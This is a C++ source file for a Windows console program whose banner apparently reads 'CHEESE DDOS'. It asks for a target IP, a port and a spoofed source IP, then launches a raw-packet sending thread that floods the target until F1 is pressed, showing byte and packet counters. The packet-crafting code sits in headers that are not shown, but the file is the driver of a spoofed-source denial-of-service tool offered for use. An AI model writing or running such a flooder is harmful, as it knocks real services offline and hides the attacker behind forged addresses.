#include <iostream>
#include <thread>
#include<chrono>
#include <string>
#include <atomic>
#include <stdexcept>
#include "sender.h"
#include "raw_sender.h"
using namespace std;

atomic<bool> is_sending(true);
void exit_program(const string& message) {
	cerr << message << endl;
	is_sending = false;
	exit(1);
}
void keyPressFailSafe() {
	while (true) {
		if (GetAsyncKeyState(VK_F1)) {
			is_sending = false;
			cout << endl << "F1 pressed, stopping program" << endl;
			break;
		}
		this_thread::sleep_for(chrono::milliseconds(100));
	}
}
int main() {
	HWND console = GetConsoleWindow();
	RECT ConsoleRect;
	GetWindowRect(console, &ConsoleRect);
	HANDLE hConsole = GetStdHandle(STD_OUTPUT_HANDLE);
	MoveWindow(console, ConsoleRect.left, ConsoleRect.top, 800, 500, TRUE);
	SetConsoleTextAttribute(hConsole, 10);
	string target_ip;
	int target_port;
	string spoofed_ip;
	cout << R"( ______   ___   ___   ______   ______   ______       ______   ______   ______   ______      
/_____/\ /__/\ /__/\ /_____/\ /_____/\ /_____/\     /_____/\ /_____/\ /_____/\ /_____/\     
\:::__\/ \::\ \\  \ \\::::_\/_\::::_\/_\::::_\/_    \:::_ \ \\:::_ \ \\:::_ \ \\::::_\/_    
 \:\ \  __\::\/_\ .\ \\:\/___/\\:\/___/\\:\/___/\    \:\ \ \ \\:\ \ \ \\:\ \ \ \\:\/___/\   
  \:\ \/_/\\:: ___::\ \\::___\/_\_::._\:\\::___\/_    \:\ \ \ \\:\ \ \ \\:\ \ \ \\_::._\:\  
   \:\_\ \ \\: \ \\::\ \\:\____/\ /____\:\\:\____/\    \:\/.:| |\:\/.:| |\:\_\ \ \ /____\:\ 
    \_____\/ \__\/ \::\/ \_____\/ \_____\/ \_____\/     \____/_/ \____/_/ \_____\/ \_____\/ 
                                                                                            )" << endl;
	cout << "enter ip: ";
	cin >> target_ip;
	cout << endl << "enter port: ";
	cin >> target_port;
	cout << endl << "enter spoofed ip: ";
	cin >> spoofed_ip;

	try {
		RawSender raw_sender(target_ip, target_port, spoofed_ip);
		thread send_thread(&RawSender::start_sending, &raw_sender);
		
		thread keypress_thread(keyPressFailSafe);
		cout << endl <<"Total Bytes Sent: 0" << endl;
		cout << "Total Packets Sent: 0" << endl;
		cout << "sending packets... press F1 to stop";

		keypress_thread.join();
		send_thread.join();
	}
	catch (const exception& e) {
		exit_program("Error: " + string(e.what()));
	}
	return 0;
}